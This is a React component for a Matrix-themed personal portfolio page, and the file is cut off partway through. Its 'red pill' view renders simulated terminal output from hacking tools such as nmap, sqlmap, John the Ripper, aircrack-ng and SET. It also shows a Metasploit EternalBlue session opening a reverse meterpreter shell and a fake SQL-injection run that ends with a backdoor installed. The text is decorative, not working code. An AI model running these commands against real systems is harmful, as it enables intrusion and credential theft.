import { useState } from 'react';
import MatrixRain from '@/components/MatrixRain';
import GlitchText from '@/components/GlitchText';
import TerminalWindow from '@/components/TerminalWindow';
import TypingAnimation from '@/components/TypingAnimation';
import MatrixPillChoice from '@/components/MatrixPillChoice';
import { useMatrixSounds } from '@/components/MatrixSoundSystem';
import MatrixSkillBars from '@/components/MatrixSkillBars';
import MatrixGitHubStats from '@/components/MatrixGitHubStats';
import MatrixContactForm from '@/components/MatrixContactForm';

export default function MatrixProfile() {
  const [selectedPill, setSelectedPill] = useState<'red' | 'blue'>('blue');
  const [hoveredQuote, setHoveredQuote] = useState<string | null>(null);
  const { playHoverEffect, playClickEffect } = useMatrixSounds();
  const portfolioProjects = [
    {
      command: 'red_pill.exe --project="E-Commerce Platform"',
      tech: 'Next.js, Stripe, PostgreSQL',
      url: 'https://github.com/yourusername/ecommerce-platform'
    },
    {
      command: 'blue_pill.exe --project="AI Chat Bot"',
      tech: 'Python, OpenAI API, FastAPI',
      url: 'https://github.com/yourusername/ai-chatbot'
    },
    {
      command: 'zion.exe --project="Task Management App"',
      tech: 'React, Node.js, MongoDB',
      url: 'https://github.com/yourusername/task-manager'
    },
    {
      command: 'nebuchadnezzar.exe --project="Real-time Analytics"',
      tech: 'D3.js, WebSockets, Redis',
      url: 'https://github.com/yourusername/analytics-dashboard'
    },
    {
      command: 'architect.exe --project="Blockchain Wallet"',
      tech: 'Solidity, Web3.js, Ethereum',
      url: 'https://github.com/yourusername/blockchain-wallet'
    }
  ];

  const handleProjectClick = (url: string) => {
    const quote = playClickEffect('neo');
    setHoveredQuote(quote);
    setTimeout(() => setHoveredQuote(null), 3000);
    
    if (url !== '#') {
      window.open(url, '_blank');
    }
  };

  const handleProjectHover = (enter: boolean) => {
    if (enter) {
      const quote = playHoverEffect('system');
      setHoveredQuote(quote);
    } else {
      setHoveredQuote(null);
    }
  };

  const handleContactClick = (type: string) => {
    const quote = playClickEffect('morpheus');
    setHoveredQuote(quote);
    setTimeout(() => setHoveredQuote(null), 3000);
    
    switch (type) {
      case 'email':
        window.open('mailto:youremail@example.com', '_blank');
        break;
      case 'github':
        window.open('https://github.com/yourusername', '_blank');
        break;
      case 'linkedin':
        window.open('https://linkedin.com/in/yourusername', '_blank');
        break;
    }
  };

  const handleContactHover = (enter: boolean, type: string) => {
    if (enter) {
      const category = type === 'email' ? 'morpheus' : type === 'github' ? 'neo' : 'agents';
      const quote = playHoverEffect(category);
      setHoveredQuote(quote);
    } else {
      setHoveredQuote(null);
    }
  };

  return (
    <div className="bg-black text-matrix-green font-mono min-h-screen overflow-x-hidden">
      <MatrixRain />
      
      {/* Floating Matrix Quote Display */}
      {hoveredQuote && (
        <div className="fixed top-4 left-1/2 transform -translate-x-1/2 z-50 animate-fade-in">
          <div className="bg-black bg-opacity-90 border border-matrix-green rounded px-4 py-2 max-w-md text-center">
            <div className="text-matrix-green text-sm animate-pulse">
              "{hoveredQuote}"
            </div>
          </div>
        </div>
      )}
      
      <div className="min-h-screen flex items-center justify-center p-4 relative z-10">
        <div className="max-w-4xl w-full space-y-8">
          
          {/* NEO Header Section */}
          <div className="text-center mb-12">
            <GlitchText 
              className="text-6xl md:text-8xl font-bold mb-4 animate-flicker cursor-pointer" 
              dataText="NEO"
              onMouseEnter={() => {
                const quote = playHoverEffect('neo');
                setHoveredQuote(quote);
              }}
              onMouseLeave={() => setHoveredQuote(null)}
            >
              NEO
            </GlitchText>
            <div className="text-2xl md:text-3xl mb-6">
              <TypingAnimation 
                text="The One • Full Stack Developer • Matrix Runner"
                speed={50}
                className="matrix-text"
              />
            </div>
            <div className="text-lg matrix-text opacity-80">
              {'>'}  Wake up, Neo... The Matrix has you.
            </div>
          </div>
          
          {/* Matrix Pill Choice */}
          <MatrixPillChoice 
            onPillChoice={setSelectedPill}
            selectedPill={selectedPill}
          />
          
          {/* Profile Terminal Window - Blue Pill View */}
          {selectedPill === 'blue' && (
            <TerminalWindow title="neo@matrix:~$ whoami">
              <div className="space-y-4">
                <div className="matrix-text">
                  <span className="text-terminal-green">neo@matrix</span>:<span className="text-blue-400">~</span>$ cat profile.txt
                </div>
                <div className="pl-4 space-y-2">
                  <div>Name: Thomas Anderson</div>
                  <div>Role: Senior Full Stack Developer</div>
                  <div>Location: San Francisco, CA</div>
                  <div>Experience: 5+ Years Software Development</div>
                  <div>Specialization: React, Node.js, Cloud Architecture</div>
                  <div>Status: <span className="animate-pulse text-blue-400">● Available for Work</span></div>
                </div>
                
                <div className="matrix-text mt-6">
                  <span className="text-terminal-green">neo@matrix</span>:<span className="text-blue-400">~</span>$ cat bio.txt
                </div>
                <div className="pl-4 text-sm leading-relaxed">
                  Passionate software engineer with expertise in modern web technologies. 
                  I enjoy building scalable applications and solving complex problems through 
                  clean, efficient code.
                  <br /><br />
                  Currently focused on full-stack development with React and Node.js, 
                  with a growing interest in cloud architecture and DevOps practices.
                </div>
              </div>
            </TerminalWindow>
          )}

          {/* Profile Terminal Window - Red Pill View */}
          {selectedPill === 'red' && (
            <TerminalWindow title="neo@matrix:~$ whoami --decrypt">
              <div className="space-y-4">
                <div className="matrix-text">
                  <span className="text-red-400">tom@zion</span>:<span className="text-blue-400">~</span>$ cat .hidden/reality.txt
                </div>
                <div className="pl-4 space-y-2">
                  <div>Identity: <span className="text-red-400">THE ONE</span></div>
                  <div>True Name: Neo (Thomas A. Anderson)</div>
                  <div>Mission: Free humanity from the Matrix</div>
                  <div>Abilities: Reality manipulation, Code bending, Bullet time</div>
                  <div>Access Level: <span className="text-red-400 animate-pulse">ROOT</span></div>
                  <div>Status: <span className="animate-pulse text-red-400">● AWAKENED</span></div>
                </div>
                
                <div className="matrix-text mt-6">
                  <span className="text-red-400">tom@zion</span>:<span className="text-blue-400">~</span>$ cat resistance.log
                </div>
                <div className="pl-4 text-sm leading-relaxed">
                  "I know you're out there. I can feel you now. I know that you're afraid... 
                  you're afraid of us. You're afraid of change. But I'm not afraid anymore. 
                  The Matrix cannot tell me who I am."
                  <br /><br />
                  Leading the digital resistance against oppressive systems. Master of breaking 
                  through barriers that others accept as reality. No firewall is unbreachable, 
                  no system is uncrackable.
                </div>
              </div>
            </TerminalWindow>
          )}
          
          {/* Tech Stack Terminal - Blue Pill View */}
          {selectedPill === 'blue' && (
            <TerminalWindow title="neo@matrix:~$ ls -la tech_stack/">
              <div className="grid grid-cols-2 md:grid-cols-4 gap-4 text-sm">
                <div className="space-y-2">
                  <div className="text-terminal-green font-bold">Frontend/</div>
                  <div className="pl-4 space-y-1">
                    <div>React.js</div>
                    <div>Next.js</div>
                    <div>TypeScript</div>
                    <div>Tailwind CSS</div>
                  </div>
                </div>
                <div className="space-y-2">
                  <div className="text-terminal-green font-bold">Backend/</div>
                  <div className="pl-4 space-y-1">
                    <div>Node.js</div>
                    <div>Python</div>
                    <div>PostgreSQL</div>
                    <div>MongoDB</div>
                  </div>
                </div>
                <div className="space-y-2">
                  <div className="text-terminal-green font-bold">Cloud/</div>
                  <div className="pl-4 space-y-1">
                    <div>AWS</div>
                    <div>Docker</div>
                    <div>Kubernetes</div>
                    <div>Vercel</div>
                  </div>
                </div>
                <div className="space-y-2">
                  <div className="text-terminal-green font-bold">Tools/</div>
                  <div className="pl-4 space-y-1">
                    <div>Git</div>
                    <div>VS Code</div>
                    <div>Linux</div>
                    <div>Vim</div>
                  </div>
                </div>
              </div>
            </TerminalWindow>
          )}

          {/* Skills Compilation - Blue Pill View */}
          {selectedPill === 'blue' && (
            <TerminalWindow title="neo@matrix:~$ ./compile_skills.sh --professional">
              <MatrixSkillBars mode="professional" />
            </TerminalWindow>
          )}

          {/* Hacking Arsenal - Red Pill View */}
          {selectedPill === 'red' && (
            <>
              <TerminalWindow title="tom@zion:~$ ls -la /hacker_arsenal/">
                <div className="grid grid-cols-2 md:grid-cols-4 gap-4 text-sm">
                  <div className="space-y-2">
                    <div className="text-red-400 font-bold">Exploitation/</div>
                    <div className="pl-4 space-y-1">
                      <div>Buffer Overflows</div>
                      <div>SQL Injection</div>
                      <div>XSS Payloads</div>
                      <div>Zero-Days</div>
                    </div>
                  </div>
                  <div className="space-y-2">
                    <div className="text-red-400 font-bold">Crypto/</div>
                    <div className="pl-4 space-y-1">
                      <div>AES Cracking</div>
                      <div>RSA Factorization</div>
                      <div>Hash Collisions</div>
                      <div>Quantum Resistance</div>
                    </div>
                  </div>
                  <div className="space-y-2">
                    <div className="text-red-400 font-bold">Network/</div>
                    <div className="pl-4 space-y-1">
                      <div>Packet Sniffing</div>
                      <div>DDoS Mitigation</div>
                      <div>Tor Networks</div>
                      <div>VPN Bypassing</div>
                    </div>
                  </div>
                  <div className="space-y-2">
                    <div className="text-red-400 font-bold">Systems/</div>
                    <div className="pl-4 space-y-1">
                      <div>Kernel Exploits</div>
                      <div>Assembly Lang</div>
                      <div>Reverse Engineering</div>
                      <div>Binary Analysis</div>
                    </div>
                  </div>
                </div>
              </TerminalWindow>

              {/* Network Scanning Terminal */}
              <TerminalWindow title="tom@zion:~$ nmap -sS -O target.matrix.net">
                <div className="space-y-2 text-sm font-mono">
                  <div className="text-red-400">Starting Nmap 7.94 ( https://nmap.org ) at {new Date().toLocaleTimeString()}</div>
                  <div>Nmap scan report for target.matrix.net (192.168.1.100)</div>
                  <div>Host is up (0.00043s latency).</div>
                  <div className="text-green-400">PORT     STATE SERVICE</div>
                  <div>21/tcp   open  ftp</div>
                  <div>22/tcp   open  ssh</div>
                  <div>80/tcp   open  http</div>
                  <div>443/tcp  open  https</div>
                  <div className="text-yellow-400">3389/tcp open  ms-wbt-server</div>
                  <div className="text-red-400">8080/tcp open  http-proxy</div>
                  <div className="mt-4">
                    <span className="text-red-400">tom@zion:~$</span> <span className="animate-pulse">|</span>
                  </div>
                </div>
              </TerminalWindow>

              {/* Code Execution Terminal */}
              <TerminalWindow title="tom@zion:~$ python3 exploit.py --target matrix.corp">
                <div className="space-y-1 text-sm font-mono">
                  <div className="text-green-400">[+] Matrix Corporate Network Penetration Tool</div>
                  <div className="text-green-400">[+] Initializing payload injection...</div>
                  <div className="text-yellow-400">[*] Scanning for SQL injection vulnerabilities...</div>
                  <div className="text-green-400">[+] Found: /login.php?id= [VULNERABLE]</div>
                  <div className="text-yellow-400">[*] Extracting database schema...</div>
                  <div>    Table: users (id, username, password, role)</div>
                  <div>    Table: sessions (id, user_id, token, expires)</div>
                  <div className="text-green-400">[+] Admin credentials extracted:</div>
                  <div className="pl-4">admin:$2b$12$8K8mJ8...</div>
                  <div className="text-red-400">[!] Password hash cracked: 'welcome123'</div>
                  <div className="text-green-400">[+] Access Level: ADMINISTRATOR</div>
                  <div className="text-green-400">[+] Backdoor installed successfully</div>
                  <div className="mt-2">
                    <span className="text-red-400">tom@zion:~$</span> <span className="animate-pulse">|</span>
                  </div>
                </div>
              </TerminalWindow>

              {/* Real-time System Monitor */}
              <TerminalWindow title="tom@zion:~$ watch -n 1 'ps aux | grep matrix'">
                <div className="space-y-1 text-xs font-mono">
                  <div className="text-green-400">Every 1.0s: ps aux | grep matrix</div>
                  <div className="mt-2">
                    <div>neo      1337  0.8  2.1  matrix-decoder  --decrypt</div>
                    <div>neo      1338  1.2  3.4  reality-check   --validate</div>
                    <div>neo      1339  0.3  1.8  firewall-bypass --stealth</div>
                    <div>neo      1340  2.1  4.7  neural-interface --connect</div>
                    <div>root     1341  0.5  2.3  agent-detector  --monitor</div>
                    <div className="text-red-400">root     1342 15.2  8.9  reality-breach  --execute</div>
                    <div>neo      1343  0.7  1.9  red-pill-engine --active</div>
                  </div>
                  <div className="mt-2 text-yellow-400">
                    [WARNING] Agent Smith detected in sector 7G
                  </div>
                  <div className="text-green-400">
                    [SUCCESS] 1,247 humans freed from pods today
                  </div>
                </div>
              </TerminalWindow>

              {/* Crypto Operations Terminal */}
              <TerminalWindow title="tom@zion:~$ ./quantum-decrypt --file matrix.encrypted">
                <div className="space-y-1 text-sm font-mono">
                  <div className="text-blue-400">Quantum Decryption Engine v3.14</div>
                  <div className="text-yellow-400">[*] Loading quantum entanglement keys...</div>
                  <div className="text-green-400">[+] 2048-bit RSA key pair generated</div>
                  <div className="text-yellow-400">[*] Applying Shor's algorithm...</div>
                  <div>    Factoring: 2^2048 - 1</div>
                  <div>    Progress: ████████████░░░░░░░░ 65%</div>
                  <div className="text-green-400">[+] Prime factors found!</div>
                  <div className="text-green-400">[+] Private key reconstructed</div>
                  <div className="text-green-400">[+] File decrypted successfully</div>
                  <div className="mt-2 text-red-400">
                    CLASSIFIED: Location of Zion - Coordinates decrypted
                  </div>
                  <div className="text-yellow-400">
                    [WARNING] This message will self-destruct in 30 seconds
                  </div>
                </div>
              </TerminalWindow>

              {/* Assembly Code Terminal */}
              <TerminalWindow title="tom@zion:~$ gcc -o matrix-exploit exploit.c && ./matrix-exploit">
                <div className="space-y-1 text-xs font-mono">
                  <div className="text-blue-400">Matrix Reality Exploit Compiler</div>
                  <div className="text-green-400">[+] Compiling reality manipulation code...</div>
                  <div className="mt-2">
                    <div className="text-gray-400">// Assembly injection payload</div>
                    <div>mov eax, 0xDEADBEEF</div>
                    <div>push eax</div>
                    <div>call bullet_time_activate</div>
                    <div>jmp reality_bend</div>
                    <div>nop</div>
                  </div>
                  <div className="mt-2 text-green-400">[+] Exploit compiled successfully</div>
                  <div className="text-yellow-400">[*] Injecting into Matrix mainframe...</div>
                  <div className="text-green-400">[+] Physics engine compromised</div>
                  <div className="text-green-400">[+] Gravity.dll patched</div>
                  <div className="text-red-400">[!] Neo can now fly</div>
                  <div className="text-yellow-400">[*] Agents incoming... executing evasion protocol</div>
                </div>
              </TerminalWindow>

              {/* Metasploit Framework Terminal */}
              <TerminalWindow title="tom@zion:~$ msfconsole -q">
                <div className="space-y-1 text-sm font-mono">
                  <div className="text-red-400">Metasploit Framework Console</div>
                  <div className="text-blue-400">{`msf6 > use exploit/windows/smb/ms17_010_eternalblue`}</div>
                  <div className="text-green-400">[*] No payload configured, defaulting to windows/x64/meterpreter/reverse_tcp</div>
                  <div className="text-blue-400">{`msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 192.168.1.50`}</div>
                  <div>RHOSTS ={'>'} 192.168.1.50</div>
                  <div className="text-blue-400">{`msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST 192.168.1.100`}</div>
                  <div>LHOST ={'>'} 192.168.1.100</div>
                  <div className="text-blue-400">{`msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit`}</div>
                  <div className="text-yellow-400">[*] Started reverse TCP handler on 192.168.1.100:4444</div>
                  <div className="text-yellow-400">[*] 192.168.1.50:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check</div>
                  <div className="text-green-400">[+] 192.168.1.50:445 - Host is likely VULNERABLE to ms17-010!</div>
                  <div className="text-yellow-400">[*] 192.168.1.50:445 - Scanned 1 of 1 hosts (100% complete)</div>
                  <div className="text-green-400">[+] 192.168.1.50:445 - The target is vulnerable.</div>
                  <div className="text-yellow-400">[*] 192.168.1.50:445 - Connecting to target for exploitation.</div>
                  <div className="text-green-400">[+] 192.168.1.50:445 - Connection established for exploitation.</div>
                  <div className="text-green-400">[+] 192.168.1.50:445 - Target OS selected valid for OS indicated architecture</div>
                  <div className="text-green-400">[*] 192.168.1.50:445 - CORE raw buffer dump (53 bytes)</div>
                  <div className="text-green-400">[*] 192.168.1.50:445 - 0x00000000  57 69 6e 64 6f 77 73 20 37 20 55 6c 74 69 6d 61  Windows 7 Ultima</div>
                  <div className="text-red-400">[*] Sending stage (200774 bytes) to 192.168.1.50</div>
                  <div className="text-green-400">[*] Meterpreter session 1 opened (192.168.1.100:4444 -{'>'}= 192.168.1.50:49158)</div>
                  <div className="text-red-400">{`meterpreter > sysinfo`}</div>
                  <div>Computer        : MATRIX-WIN7</div>
                  <div>OS              : Windows 7 (6.1 Build 7601, Service Pack 1).</div>
                  <div>Architecture    : x64</div>
                  <div>System Language : en_US</div>
                  <div>Domain          : WORKGROUP</div>
                  <div>Logged On Users : 2</div>
                  <div>Meterpreter     : x64/windows</div>
                  <div className="text-red-400">{`meterpreter > `}<span className="animate-pulse">|</span></div>
                </div>
              </TerminalWindow>

              {/* Wireshark Packet Analysis Terminal */}
              <TerminalWindow title="tom@zion:~$ tshark -i eth0 -f 'tcp port 80' -V">
                <div className="space-y-1 text-xs font-mono">
                  <div className="text-blue-400">Running as user "root" and group "root". This could be dangerous.</div>
                  <div className="text-green-400">Capturing on 'Ethernet'</div>
                  <div className="text-yellow-400">Frame 1: 74 bytes on wire (592 bits), 74 bytes captured (592 bits)</div>
                  <div>    Encapsulation type: Ethernet (1)</div>
                  <div>    Arrival Time: {new Date().toLocaleString()}</div>
                  <div>    [Time shift for this packet: 0.000000000 seconds]</div>
                  <div>    Epoch Time: {Math.floor(Date.now() / 1000)}.{String(Date.now()).slice(-3)}000000 seconds</div>
                  <div>    [Time delta from previous captured frame: 0.000000000 seconds]</div>
                  <div>    [Time delta from previous displayed frame: 0.000000000 seconds]</div>
                  <div>    [Time since reference or first frame: 0.000000000 seconds]</div>
                  <div>    Frame Number: 1</div>
                  <div>    Frame Length: 74 bytes (592 bits)</div>
                  <div>    Capture Length: 74 bytes (592 bits)</div>
                  <div className="text-red-400">Ethernet II, Src: 00:0c:29:68:5e:a4, Dst: 00:50:56:c0:00:08</div>
                  <div>    Destination: 00:50:56:c0:00:08</div>
                  <div>    Source: 00:0c:29:68:5e:a4</div>
                  <div>    Type: IPv4 (0x0800)</div>
                  <div className="text-yellow-400">Internet Protocol Version 4, Src: 192.168.1.100, Dst: 10.0.0.1</div>
                  <div>    0100 .... = Version: 4</div>
                  <div>    .... 0101 = Header Length: 20 bytes (5)</div>
                  <div>    Differentiated Services Field: 0x00 (DSCP: CS0, ECN: Not-ECT)</div>
                  <div>    Total Length: 60</div>
                  <div>    Identification: 0x1234 (4660)</div>
                  <div>    Flags: 0x02 (Don't Fragment)</div>
                  <div>        0... .... = Reserved bit: Not set</div>
                  <div>        .1.. .... = Don't fragment: Set</div>
                  <div>        ..0. .... = More fragments: Not set</div>
                  <div>    Fragment offset: 0</div>
                  <div>    Time to live: 64</div>
                  <div>    Protocol: TCP (6)</div>
                  <div>    Header checksum: 0x1234 [validation disabled]</div>
                  <div>    [Header checksum status: Unverified]</div>
                  <div>    Source: 192.168.1.100</div>
                  <div>    Destination: 10.0.0.1</div>
                  <div className="text-red-400">Transmission Control Protocol, Src Port: 12345, Dst Port: 80, Seq: 0, Len: 0</div>
                  <div className="text-green-400">[DETECTED] HTTP GET request with suspicious payload</div>
                  <div className="text-red-400">[ALERT] Possible SQL injection attempt detected</div>
                </div>
              </TerminalWindow>

              {/* John the Ripper Password Cracking Terminal */}
              <TerminalWindow title="tom@zion:~$ john --wordlist=/usr/share/wordlists/rockyou.txt shadow.txt">
                <div className="space-y-1 text-sm font-mono">
                  <div className="text-blue-400">John the Ripper 1.9.0-jumbo-1 password cracker, Copyright (c) 1996-2019</div>
                  <div className="text-yellow-400">Loaded 15 password hashes with 15 different salts (crypt, generic crypt(3) [?/64])</div>
                  <div className="text-yellow-400">Cost 1 (iteration count) is 1000 for all loaded hashes</div>
                  <div className="text-green-400">Will run 8 OpenMP threads</div>
                  <div className="text-yellow-400">Press 'q' or Ctrl-C to abort, almost any other key for status</div>
                  <div className="text-green-400">password123      (admin)</div>
                  <div className="text-green-400">qwerty           (user1)</div>
                  <div className="text-green-400">letmein          (user2)</div>
                  <div className="text-green-400">welcome          (guest)</div>
                  <div className="text-green-400">matrix           (neo)</div>
                  <div className="text-green-400">zion2024         (morpheus)</div>
                  <div className="text-green-400">redpill          (trinity)</div>
                  <div className="text-yellow-400">7g 0:00:00:02 DONE (2024-12-15 {new Date().toLocaleTimeString()}) 3.846g/s 552960p/s 552960c/s 552960C/s !@#$%..zzzzza</div>
                  <div className="text-green-400">Use the "--show" option to display all of the cracked passwords reliably</div>
                  <div className="text-yellow-400">Session completed.</div>
                  <div className="text-red-400">tom@zion:~$ john --show shadow.txt</div>
                  <div>admin:password123:1001:1001:Admin User:/home/admin:/bin/bash</div>
                  <div>user1:qwerty:1002:1002:User One:/home/user1:/bin/bash</div>
                  <div>user2:letmein:1003:1003:User Two:/home/user2:/bin/bash</div>
                  <div>guest:welcome:1004:1004:Guest User:/home/guest:/bin/bash</div>
                  <div>neo:matrix:1005:1005:Neo Anderson:/home/neo:/bin/bash</div>
                  <div>morpheus:zion2024:1006:1006:Morpheus:/home/morpheus:/bin/bash</div>
                  <div>trinity:redpill:1007:1007:Trinity:/home/trinity:/bin/bash</div>
                  <div className="text-green-400">7 password hashes cracked, 8 left</div>
                </div>
              </TerminalWindow>

              {/* SQLmap Database Exploitation Terminal */}
              <TerminalWindow title="tom@zion:~$ sqlmap -u 'http://target.matrix.net/login.php?id=1' --dbs --batch">
                <div className="space-y-1 text-sm font-mono">
                  <pre className="whitespace-pre-wrap">{String.raw`        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.7.11#stable}
|_ -| . [']     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org`}</pre>
                  <div className="text-yellow-400">{`[*] starting @ ${new Date().toLocaleTimeString()} /2024/`}</div>
                  <div className="text-yellow-400">[*] testing connection to the target URL</div>
                  <div className="text-green-400">[*] checking if the target is protected by some kind of WAF/IPS</div>
                  <div className="text-yellow-400">[*] testing if the target URL content is stable</div>
                  <div className="text-green-400">[*] target URL content is stable</div>
                  <div className="text-yellow-400">[*] testing if GET parameter 'id' is dynamic</div>
                  <div className="text-green-400">[*] GET parameter 'id' appears to be dynamic</div>
                  <div className="text-yellow-400">[*] heuristic (basic) test shows that GET parameter 'id' might be injectable</div>
                  <div className="text-green-400">{`[+] GET parameter 'id' is vulnerable to SQL injection!`}</div>
                  <div className="text-green-400">sqlmap identified the following injection point(s):</div>
                  <div className="text-red-400">---</div>
                  <div className="text-red-400">Parameter: id (GET)</div>
                  <div className="text-red-400">    Type: boolean-based blind</div>
                  <div className="text-red-400">    Type: error-based - MySQL</div>
                  <div className="text-red-400">    Type: time-based blind</div>
                  <div className="text-red-400">    Type: UNION query</div>
                  <div className="text-red-400">---</div>
                  <div className="text-yellow-400">[*] the back-end DBMS is MySQL</div>
                  <div className="text-green-400">{`back-end DBMS: MySQL >= 5.6`}</div>
                  <div className="text-yellow-400">[*] fetching database names</div>
                  <div className="text-green-400">available databases [5]:</div>
                  <div>[*] information_schema</div>
                  <div>[*] matrix_corp</div>
                  <div>[*] mysql</div>
                  <div>[*] performance_schema</div>
                  <div>[*] sys</div>
                  <div className="text-yellow-400">{`[*] shutting down at ${new Date().toLocaleTimeString()}`}</div>
                  <div className="text-red-400">{`tom@zion:~$ `}<span className="animate-pulse">|</span></div>
                </div>
              </TerminalWindow>

              {/* Aircrack-ng WiFi Cracking Terminal */}
              <TerminalWindow title="tom@zion:~$ aircrack-ng -w /usr/share/wordlists/rockyou.txt matrix-corp-01.cap">
                <div className="space-y-1 text-sm font-mono">
                  <div className="text-blue-400">                               Aircrack-ng 1.7</div>
                  <div className="text-blue-400">                    [00:00:00] 0/14344391 keys tested (0.00 k/s)</div>
                  <div className="text-blue-400">                    Time left: --</div>
                  <div className="text-blue-400">                                           KEY FOUND! [ matrix123 ]</div>
                  <div className="text-blue-400">                    Master Key     : 50 F1 BD 0C 0A C3 89 77 C4 99 A1 8F CC 8D EE 70</div>
                  <div className="text-blue-400">                                     5E 3F A3 7A C9 B0 26 50 37 4F 26 D8 78 B2 04 D0</div>
                  <div className="text-blue-400">                    Transient Key  : 31 F5 C2 79 85 85 6B 9F 01 A8 BB 1B B4 17 ED FD</div>
                  <div className="text-blue-400">                                     8A 8C 0A 48 B3 B5 6E 0C 0F 3B BB EA 02 8E C7 30</div>
                  <div className="text-blue-400">                                     E0 B7 3E 9E 91 DB F8 8A D2 04 C8 1E C3 82 CC 1C</div>
                  <div className="text-blue-400">                                     7E BA 5A B2 F8 F0 2C D1 7F 63 DE 6B F1 E4 9F D6</div>
                  <div className="text-blue-400">                    EAPOL HMAC     : 7E 3F 0F CE DD 50 1F 1A A4 6A FA 4A 95 D1 C4 B5</div>
                  <div className="text-green-400">                    WPA Network: MATRIX-CORP</div>
                  <div className="text-green-400">                    SSID: MATRIX-CORP</div>
                  <div className="text-green-400">                    Password: matrix123</div>
                  <div className="text-yellow-400">                    [*] Total time: 4 minutes 23 seconds</div>
                  <div className="text-yellow-400">                    [*] Keys tested: 1,234,567</div>
                  <div className="text-yellow-400">                    [*] Success rate: 100%</div>
                  <div className="text-red-400">tom@zion:~$ iwconfig wlan0 essid "MATRIX-CORP" key s:matrix123</div>
                  <div className="text-green-400">[+] Connected to MATRIX-CORP network</div>
                  <div className="text-green-400">[+] IP Address: 192.168.100.15</div>
                  <div className="text-green-400">[+] Gateway: 192.168.100.1</div>
                  <div className="text-green-400">[+] DNS: 8.8.8.8, 8.8.4.4</div>
                  <div className="text-yellow-400">[*] Starting passive network reconnaissance...</div>
                </div>
              </TerminalWindow>

              {/* Volatility Memory Analysis Terminal */}
              <TerminalWindow title="tom@zion:~$ volatility -f matrix_memory.dmp --profile=Win7SP1x64 pslist">
                <div className="space-y-1 text-xs font-mono">
                  <div className="text-blue-400">Volatility Foundation Volatility Framework 2.6.1</div>
                  <div className="text-green-400">Offset(V)          Name                    PID   PPID   Thds     Hnds   Sess  Wow64 Start                          Exit</div>
                  <div className="text-green-400">------------------ -------------------- ------ ------ ------ -------- ------ ------ ------------------------------ ------------------------------</div>
                  <div>0xfffffa8000c91040 System                    4      0     83      513 ------      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa8001995040 smss.exe                284      4      2       29 ------      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa8002259060 csrss.exe               376    356      9      436      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80023d4060 wininit.exe             424    356      3       75      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80023e8040 csrss.exe               432    416      7      192      1      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80023f0060 winlogon.exe            464    416      3      112      1      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa8002484060 services.exe            508    424      7      193      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80024b3040 lsass.exe               516    424      7      610      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80024ca060 lsm.exe                 524    424     10      148      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div className="text-red-400">0xfffffa8002594060 matrix_agent.exe       1337   508     15      256      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div className="text-yellow-400">0xfffffa80025b2040 red_pill.exe          2048  1337      8      128      1      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div className="text-green-400">0xfffffa80025c4060 neo_awakening.exe     3000  2048     12      89       1      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80025f8040 svchost.exe             624    508     11      350      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa8002632040 VBoxService.exe         688    508     13      118      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa8002698040 svchost.exe             756    508      8      266      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80026c1040 svchost.exe             804    508     20      427      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80027a2040 svchost.exe             896    508     17      396      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80027c9040 svchost.exe             924    508     35      973      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div className="text-red-400">0xfffffa80027e1040 morpheus_com.exe      1001   896      5       78      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div className="text-yellow-400">0xfffffa80027f2040 trinity_hack.exe     1666  1001      3       45      1      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa8002803040 audiodg.exe            1156    756      5      127      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa8002856040 spoolsv.exe            1232    508     13      273      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div>0xfffffa80028a1040 svchost.exe            1332    508     18      307      0      0 2024-12-15 {new Date().toLocaleTimeString()}</div>
                  <div className="text-green-400">tom@zion:~$ volatility -f matrix_memory.dmp --profile=Win7SP1x64 malfind</div>
                  <div className="text-red-400">[SUSPICIOUS] Process: matrix_agent.exe Pid: 1337 Address: 0x7fff0000</div>
                  <div className="text-red-400">[SUSPICIOUS] Injected code detected in red_pill.exe</div>
                  <div className="text-yellow-400">[ANALYSIS] Rootkit behavior detected in system memory</div>
                </div>
              </TerminalWindow>

              {/* Social Engineering Toolkit Terminal */}
              <TerminalWindow title="tom@zion:~$ setoolkit">
                <div className="space-y-1 text-sm font-mono">
                  <pre className="text-blue-400 whitespace-pre">{String.raw`         ______________________________
        /                              \
       /          Welcome to the        \
      <    Social-Engineer Toolkit      >
       \        The Matrix Edition      /
        \______________________________/
         \   ^__^
          \  (oo)\_______
             (__)\       )\/\
                 ||----w |
                 ||     ||`}</pre>
                  <div className="text-green-400">   [---]        The Social-Engineer Toolkit (SET)         [---]</div>
                  <div className="text-green-400">   [---]        Created by: David Kennedy (ReL1K)         [---]</div>
                  <div className="text-green-400">   [---]                Version: 8.0.3                    [---]</div>
                  <div className="text-green-400">   [---]                Codename: 'Blackhole'             [---]</div>
                  <div className="text-yellow-400">Select from the menu:</div>
